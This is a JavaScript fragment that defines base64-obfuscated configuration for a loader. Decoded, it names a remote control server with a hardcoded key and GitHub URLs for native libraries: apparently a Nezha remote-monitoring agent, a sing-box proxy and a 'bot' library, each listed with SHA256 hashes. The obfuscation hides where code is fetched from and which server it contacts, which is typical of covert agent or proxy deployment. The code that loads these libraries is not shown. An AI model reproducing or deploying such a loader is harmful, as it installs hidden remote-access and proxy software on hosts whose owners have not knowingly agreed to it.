var SERVER = _dx("bnouenh5ZGsx" + "NzE1LmRwZG5z" + "Lm9yZzo0NDM=");
var KEY = _dx("QkZidnB4U2xCVFV" + "1Z3AzZ0R6ZXpWS2" + "taMjJCVjBDZUw=");
var TLS = 1;
var SO_URLS = {
  x64: _dx("aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcm" + "NvbnRlbnQuY29tL3p4MTQ0Ny9ueHNv" + "L21haW4vbmV6aGFfYWdlbnQuc28="),
  arm64: _dx("aHR0cHM6Ly9yYXcuZ2l0aHVidXNlcmNv" + "bnRlbnQuY29tL3p4MTQ0Ny9ueHNvL21h" + "aW4vbmV6aGFfYWdlbnRfYXJtNjQuc28=")
};
var SO_SHA256S = {
  x64: "7c75d5ede5a702c931a01999e139562d1b0b686d382815c9cdda02ebec82d89f",
  arm64: "4d1a8ff6377dae2bb6062cb47013207cf1202e1d8292943760d260b2942e2fe8"
};
// Node native libraries for the plugin build (s = core, c = link);
// the Node loader below does not use these fields.
var NODE_LIB_URLS = {
  s: { x64: _dx("aHR0cHM6Ly9yYXcuZ2l0aHVidXNl" + "cmNvbnRlbnQuY29tL3p4MTQ0Ny9u" + "eHNvL3hzL3Npbmdib3guc28="), arm64: _dx("aHR0cHM6Ly9yYXcuZ2l0aHVidXNl" + "cmNvbnRlbnQuY29tL3p4MTQ0Ny9u" + "eHNvL3hzL3Npbmdib3hfYXJtNjQu" + "c28=") },
  c: { x64: _dx("aHR0cHM6Ly9yYXcuZ2l0aHVidXNl" + "cmNvbnRlbnQuY29tL3p4MTQ0Ny9u" + "eHNvL2Nmc28vYm90LnNv"), arm64: _dx("aHR0cHM6Ly9yYXcuZ2l0aHVidXNl" + "cmNvbnRlbnQuY29tL3p4MTQ0Ny9u" + "eHNvL2Nmc28vYm90X2FybTY0LnNv") }
};
var NODE_LIB_SHA256S = {
  s: { x64: "560920bf00dd0b997c36cf8d81e128567ca31d1935e666964bc4840bb90d43e1", arm64: "261447bf7314b2cae51aff3042552c9160f5892d242afafa4b7779153a1d8bd6" },
  c: { x64: "93a2882943659ef02b1bf31d5f2e6d1b925791a58c901639d4408340a4612e10", arm64: "570ce9a13452484e227d18e9b3eee77764d1bbce3d25e8618de4bc13a6ef169c" }
};

